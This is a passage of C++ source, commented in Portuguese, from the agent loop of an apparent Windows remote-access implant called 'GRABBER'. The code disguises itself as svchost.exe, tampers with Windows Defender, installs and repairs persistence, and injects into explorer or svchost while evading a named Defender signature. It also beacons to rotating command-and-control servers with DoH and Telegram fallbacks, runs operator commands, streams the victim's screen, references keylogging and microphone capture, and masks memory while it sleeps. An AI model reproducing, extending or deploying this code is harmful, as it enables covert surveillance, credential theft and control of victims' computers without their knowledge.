        agent_log("implant_key_len=" + std::to_string(g_implant_key.size()) + XOBF(" token=")+ narrow_utf8(config.token.substr(0, 12)));
        SetEnvironmentVariableW(L"GRABBER_IMPLANT_KEY", nullptr);
    }
    if (g_implant_key.empty()) load_migration_implant_key();
    load_migration_tls_env();
    {
        // O STAGE1 grava o PFX de cliente com DPAPI maquina; o agente que veio
        // pelo handoff repete a gravacao segura para nao deixar .pfx/.pass em
        // texto claro no ProgramData de instalacoes antigas.
        std::string persist_err;
        if (!tls_persist_client_from_env(&persist_err)) {
            agent_log("tls_client_persist_falhou=" + persist_err);
        }
    }
    cleanup_migration_configs();
    harden_state_dir_acl();
    if (!g_implant_key.empty()) {
        ops_set_update_key(std::string(g_implant_key.begin(), g_implant_key.end()));
    } else {
        ops_set_update_key(narrow_utf8(config.token));
    }
    agent_log("agent_start key_len=" + std::to_string(g_implant_key.size()) +
              " server=" + narrow_utf8(config.server) +
              XOBF(" token_length=")+ std::to_string(config.token.size()) +
              " id=" + narrow_utf8(config.id));

    // Modo de teste (acceptance): o chamador pediu para NAO instalar nada.
    // Sem esta guarda o agente de teste se persistia na maquina do build
    // (Run/RunOnce, tarefa e o svchost.exe do state_dir) e o teste virava
    // uma infecao do proprio host.
    bool modo_sem_instalar = false;
    {
        wchar_t sem_instalar[16] = {};
        if (GetEnvironmentVariableW(L"GRABBER_AGENT_NO_INSTALL", sem_instalar,
                                    std::size(sem_instalar)) > 0) {
            modo_sem_instalar = _wtoi(sem_instalar) != 0;
        }
    }
    if (modo_sem_instalar) {
        agent_log("modo_teste: sem stealth, sem defender_guard, sem persistencia");
    }
    const bool installer_managed = launched_from_installer_loader();
    if (installer_managed) {
        agent_log("modo_instalador: sem copia hospedeira e sem persistencia propria");
    }

    // O stealth runtime e o que copia o agente para state_dir\svchost.exe.
    // Sem essa copia, keylog_start, resident e a persistencia falham porque
    // procuram esse hospedeiro. Roda em segundo plano para nao atrasar o
    // primeiro contato com o painel.
    if (!modo_sem_instalar && !installer_managed) {
        std::thread([]() { install_stealth_runtime(); }).detach();
    }

    // Anti-barulho do Defender. No fluxo antigo isso ficava so no wmain,
    // DEPOIS do return do modo agente, e por isso nunca rodava quando o
    // binario vinha do painel: o Defender apagava o svchost.exe do state_dir
    // e o keylog_start falhava. Aqui roda sempre que o agente inicia.
    if (!modo_sem_instalar) {
        std::thread([]() {
            defender::install();
            defender::guard_start();
        }).detach();
    }

    // Persistencia. Mesmo caso do defender_guard: install_persistence() so
    // era chamado no wmain, depois do return do modo agente. O agente subia,
    // conectava e morria no reboot — persist_status respondia tudo false.
    // Aqui roda em segundo plano para nao atrasar o primeiro contato.
    if (!modo_sem_instalar && !installer_managed) {
        std::thread([]() { persistence_install("all"); }).detach();
        std::thread([]() {
            for (;;) {
                std::this_thread::sleep_for(std::chrono::minutes(5));
                persistence_repair();
            }
        }).detach();
    }

    const std::wstring mutex_nome = naming::mutex_name(L"Agent");
    HANDLE mutex = CreateMutexW(nullptr, FALSE, mutex_nome.c_str());
    if (!mutex) return 0;
    if (GetLastError() == ERROR_ALREADY_EXISTS) {
        wchar_t wait_mutex[8] = {};
        const bool aguardar = GetEnvironmentVariableW(
            L"GRABBER_AGENT_WAIT_MUTEX", wait_mutex,
            static_cast<DWORD>(std::size(wait_mutex))) > 0 &&
            wcscmp(wait_mutex, L"1") == 0;
        if (!aguardar) {
            CloseHandle(mutex);
            return 0;
        }
        // Handoff da injecao em explorer/svchost: o agente antigo fecha o
        // mutex ao sair; este assume antes de qualquer residuo de persistencia.
        const DWORD acquired = WaitForSingleObject(mutex, 15000);
        if (acquired != WAIT_OBJECT_0 && acquired != WAIT_ABANDONED) {
            CloseHandle(mutex);
            return 0;
        }
    }

    // Migracao persistente: so o dono do mutex Agent dispara a injecao. Sem
    // isso, host antigo + novo stage podiam migrar duas vezes com tokens
    // diferentes e o stage escolhia a config errada.
    bool auto_migrate_pending = false;
    uint64_t next_auto_migrate_tick = 0;
    {
        wchar_t migrated_env[8] = {};
        wchar_t no_install_env[8] = {};
        const bool already_migrated = GetEnvironmentVariableW(
            L"GRABBER_MIGRATED", migrated_env,
            static_cast<DWORD>(std::size(migrated_env))) > 0 &&
            wcscmp(migrated_env, L"1") == 0;
        const bool no_install = GetEnvironmentVariableW(
            L"GRABBER_AGENT_NO_INSTALL", no_install_env,
            static_cast<DWORD>(std::size(no_install_env))) > 0 &&
            wcscmp(no_install_env, L"1") == 0;
        const std::wstring self_path = module_path();
        const size_t self_bar = self_path.find_last_of(L"\\/");
        const std::wstring self_name =
            self_bar == std::wstring::npos ? self_path : self_path.substr(self_bar + 1);
        const bool already_legit = _wcsicmp(self_name.c_str(), L"explorer.exe") == 0 ||
                                    _wcsicmp(self_name.c_str(), L"svchost.exe") == 0;
        // Migracao sob demanda nos dois contextos. O SYSTEM fica no proprio
        // loader/tarefa de boot por padrao: a auto-migracao OBRIGAVA a gravar
        // 2p_stage_<pid>.dll no disco e o Defender pegava esse arquivo
        // (MeterBof.A). O comando "migrate" continua disponivel e grava o
        // marcador auto_migrate quando o operador quiser svchost/explorer.
        if (!already_migrated && !no_install && !already_legit &&
            file_exists(auto_migrate_path())) {
            // O primeiro contato pode acontecer antes de a rede subir no boot
            // (o download do stage retorna status 0). Mantem a tentativa em
            // aberto para repetir depois de um heartbeat bem-sucedido.
            auto_migrate_pending = true;
            next_auto_migrate_tick = GetTickCount64() + 30000;
            HANDLE auto_mutex = CreateMutexW(nullptr, FALSE,
                naming::mutex_name(L"AutoMigrate").c_str());
            const bool can_migrate = auto_mutex &&
                GetLastError() != ERROR_ALREADY_EXISTS;
            if (can_migrate) {
                const std::string result = op_migrate(config);
                agent_log("auto_migrate=" + result);
                if (result.find("\"ok\":true") != std::string::npos) {
                    std::this_thread::sleep_for(std::chrono::seconds(20));
                    return 0;
                }
            }
            if (auto_mutex) CloseHandle(auto_mutex);
        }
    }

    bool remote_active = false;
    // Svchost/servico roda na sessao 0, sem desktop interativo. Iniciar a
    // captura ali derruba o agente (access violation no DXGI); o agente
    // continua comandando normalmente, apenas sem stream de tela.
    DWORD session_id = 0;
    ProcessIdToSessionId(GetCurrentProcessId(), &session_id);
    bool stream_up = false;
    bool ctrl_up = false;
    std::wstring ctrl_server;
    std::wstring stream_server;
    int heartbeat_failures = 0;
    wchar_t test_seconds[32] = {};
    // Endpoints estaticos: GRABBER_C2_ENDPOINTS="https://a,https://b,...".
    // Falha repetida troca para o proximo antes de cair no rendezvous/DoH.
    std::vector<std::wstring> endpoints;
    {
        wchar_t raw[4096] = {};
        if (GetEnvironmentVariableW(L"GRABBER_C2_ENDPOINTS", raw,
                                    static_cast<DWORD>(std::size(raw))) > 0) {
            std::wstring text(raw);
            size_t start = 0;
            while (start <= text.size()) {
                const size_t comma = text.find(L',', start);
                std::wstring part = text.substr(
                    start, comma == std::wstring::npos ? std::wstring::npos
                                                      : comma - start);
                const size_t first = part.find_first_not_of(L" \t\r\n");
                if (first != std::wstring::npos) {
                    const size_t last = part.find_last_not_of(L" \t\r\n");
                    part = part.substr(first, last - first + 1);
                    if (!part.empty()) endpoints.push_back(part);
                }
                if (comma == std::wstring::npos) break;
                start = comma + 1;
            }
        }
    }
    size_t endpoint_index = 0;
    if (!endpoints.empty() &&
        (config.server.empty() || config.server == default_agent_server())) {
        config.server = endpoints[0];
        save_config(config);
    }
    const ULONGLONG started = GetTickCount64();
    const ULONGLONG test_limit =
        GetEnvironmentVariableW(L"GRABBER_AGENT_TEST_SECONDS",
                                test_seconds, std::size(test_seconds)) > 0
            ? std::strtoull(narrow_utf8(test_seconds).c_str(), nullptr, 10)
            : 0;
    while (true) {
        if (test_limit > 0 &&
            GetTickCount64() - started >= test_limit * 1000) {
            break;
        }
        if (heartbeat_failures >= 3 && !endpoints.empty()) {
            for (size_t tries = 0; tries < endpoints.size(); ++tries) {
                const std::wstring next = endpoints[endpoint_index++ % endpoints.size()];
                if (next != config.server) {
                    config.server = next;
                    save_config(config);
                    heartbeat_failures = 0;
                    agent_log("c2_endpoint=" + narrow_utf8(config.server));
                    break;
                }
            }
        }
        if (config.server == default_agent_server() || heartbeat_failures >= 3) {
            const std::wstring discovered =
                discover_panel_server(config.token, config.server);
            if (!discovered.empty()) {
                config.server = discovered;
                heartbeat_failures = 0;
                // grava a ultima URL boa: sobrevive a reboot, a troca de rede
                // e a reinicio do agente sem depender do rendezvous de novo
                save_config(config);
                agent_log(OBF("rendezvous_discovered=") +
                          narrow_utf8(discovered));
            }
        }
        // Cadeia de canais: com o servidor atual mudo, tenta TXT por DoH e
        // Telegram (se no ambiente) e adota o primeiro que passar no
        // handshake autenticado.
        if (config.server.empty() || config.server == default_agent_server() ||
            heartbeat_failures >= 3) {
            wchar_t dominio[256] = {};
            if (GetEnvironmentVariableW(L"GRABBER_C2_DOMAIN", dominio,
                                        static_cast<DWORD>(std::size(dominio))) > 0) {
                wchar_t telegram[256] = {};
                GetEnvironmentVariableW(L"GRABBER_C2_TELEGRAM", telegram,
                                        static_cast<DWORD>(std::size(telegram)));
                const std::string cadeia = c2_chain_probe(
                    config, narrow_utf8(dominio), narrow_utf8(telegram));
                const size_t at = cadeia.find("\"server\":\"");
                if (at != std::string::npos) {
                    const size_t ini = at + 10;
                    const size_t fim = cadeia.find('"', ini);
                    if (fim != std::string::npos) {
                        config.server = widen_utf8(cadeia.substr(ini, fim - ini));
                        heartbeat_failures = 0;
                        save_config(config);
                        agent_log("c2_chain_adotou=" + narrow_utf8(config.server));
                    }
                }
            }
        }
        if (config.server.empty() || config.server == default_agent_server()) {
            std::this_thread::sleep_for(std::chrono::seconds(5));
            continue;
        }
        std::string body = status_json(config);
        {
            // rekey por heartbeat: novo par efemero e novo sid a cada batida
            std::string pub;
            if (c2::iniciar(&pub) && !pub.empty() && body.size() > 2) {
                body = body.substr(0, body.size() - 1) + ",\"kx\":\"" + pub + "\"}";
            }
        }
        agent_log("heartbeat_body=" + body.substr(0, 240));
        std::string response;
        DWORD status = 0;
        const bool heartbeat = http_request(
                L"POST", endpoint_url(config, L"/api/agent/heartbeat"),
                body, L"application/json", response, status,
                implant_signature_header(config));
        if (heartbeat) {
            heartbeat_failures = 0;
            {
                const std::string bloco = json_object(response, "c2");
                const std::string sid = json_string(bloco, "sid");
                const std::string pub = json_string(bloco, "kx");
                if (!sid.empty() && !pub.empty() && c2::derivar(pub)) {
                    g_c2_ativo = true;
                    g_c2_sid = sid;
                    agent_log("c2_sessao=" + sid.substr(0, 8));
                }
            }
            // ACK do update A/B: o aplicador espera este arquivo para confirmar
            // que o binario novo subiu e falou com o painel.
            self_update_ack_touch();
        } else {
            ++heartbeat_failures;
        }
        agent_log("heartbeat ok=" + std::to_string(heartbeat ? 1 : 0) +
                  " status=" + std::to_string(status) +
                  " response=" + response.substr(0, 200));
        if (heartbeat) {
            remote_active = json_bool(response, "remote_active");
            const bool can_stream = remote_active && session_id != 0;
            if (auto_migrate_pending && GetTickCount64() >= next_auto_migrate_tick) {
                HANDLE auto_mutex = CreateMutexW(nullptr, FALSE,
                    naming::mutex_name(L"AutoMigrate").c_str());
                const bool can_migrate = auto_mutex &&
                    GetLastError() != ERROR_ALREADY_EXISTS;
                if (can_migrate) {
                    const std::string result = op_migrate(config);
                    agent_log("auto_migrate_retry=" + result);
                    if (result.find("\"ok\":true") != std::string::npos) {
                        if (auto_mutex) CloseHandle(auto_mutex);
                        std::this_thread::sleep_for(std::chrono::seconds(20));
                        return 0;
                    }
                }
                if (auto_mutex) CloseHandle(auto_mutex);
                next_auto_migrate_tick = GetTickCount64() + 60000;
            }
            for (const std::string& command : command_objects(response)) {                const std::string id = json_string(command, "id");
                const std::string type = json_string(command, "type");
                std::string payload = json_object(command, "payload");
                const std::string ct = json_string(command, "ct");
                if (!ct.empty() && g_c2_ativo) {
                    std::string claro;
                    if (c2::decifrar(ct, &claro)) payload = claro;
                }
                const std::string result = execute_command(
                    type, payload, config, remote_active);
                post_result(config, id, result);
            }
            // canal ao vivo (WebSocket). Se ele nao subir, o POST de quadro
            // logo abaixo continua sendo a reserva de sempre.
            if (!ctrl_up || ctrl_server != config.server) {
                ctrl_up = screen_stream_start_ctrl(config.server, config.token,
                                                   widen_utf8(agent_wire_id(config)));
                ctrl_server = config.server;
            }
            if (can_stream) {
                if (!stream_up || stream_server != config.server) {
                    if (stream_up) screen_stream_stop();
                    stream_up = screen_stream_start(config.server, config.token,
                                                    widen_utf8(agent_wire_id(config)));
                    stream_server = config.server;
                    ctrl_up = true;
                }
            } else if (stream_up) {
                screen_stream_stop();
                stream_up = false;
                ctrl_up = false;
            }
            if (can_stream) {
                std::vector<unsigned char> frame;
                bool changed = false;
                // canal ao vivo ligado = o WebSocket ja esta mandando os
                // quadros; o POST abaixo e so a reserva para quando ele cai
                if (!screen_stream_active() &&
                    !dxgi_capture(0, 62, capture_format::jpeg, frame, changed)) {
                    frame.clear();
                    capture_virtual_screen_png(frame);
                }
                if (!frame.empty()) {
                    std::string ignored;
                    DWORD frame_status = 0;
                    std::wstring url = endpoint_url(
                        config, L"/api/agent/frame");
                    url += L"&id=" + widen_utf8(agent_wire_id(config));
                    http_request(
                        L"POST", url,
                        std::string(frame.begin(), frame.end()),
                        L"image/jpeg", ignored, frame_status,
                        implant_signature_header(config));
                }
            }
        }
        // O painel manda next_poll_ms quando precisa de resposta rapida
        // (microfone ao vivo, por exemplo). Sem isso, volta ao ritmo normal.
        long poll_ms = remote_active ? 500 : 2000;
        if (!heartbeat) {
            // falhou: espera crescente ate 2 min, tentando para sempre. Sem
            // isso o alvo atras de rede ruim martelava o tunel a cada 2 s.
            const int steps = heartbeat_failures > 6 ? 6 : heartbeat_failures;
            poll_ms = 2500L * (steps > 0 ? steps : 1);
            if (poll_ms > 120000L) poll_ms = 120000L;
        }
        const double requested = json_number(response, "next_poll_ms", 0);
        if (heartbeat && requested >= 300 && requested <= 10000) {
            poll_ms = static_cast<long>(requested);
        } else {
            // intervalo irregular: 2s cravado e impressao digital de rede
            poll_ms = static_cast<long>(jitter(static_cast<uint64_t>(poll_ms), 22));
        }
        // Dead-man: se o painel nao responde ha dias, o alvo se limpa. Serve
        // para operacao que foi perdida (painel morto, cliente que sumiu) nao
        // ficar plantada numa maquina para sempre.
        deadman_tick(heartbeat);
        {
            // Heap mask durante o sono real: o session id C2 (usado so no
            // post_result da thread principal) fica cifrado no heap por todo o
            // intervalo e e restaurado antes do proximo ciclo.
            const uint64_t pausa = static_cast<uint64_t>(poll_ms);
            if (!g_c2_sid.empty()) {
                mask_region(g_c2_sid.data(), g_c2_sid.size(), pausa);
            } else {
                sleep_masked(pausa);
            }
        }
    }
    if (stream_up) screen_stream_stop();
    CloseHandle(mutex);
    return 0;
}
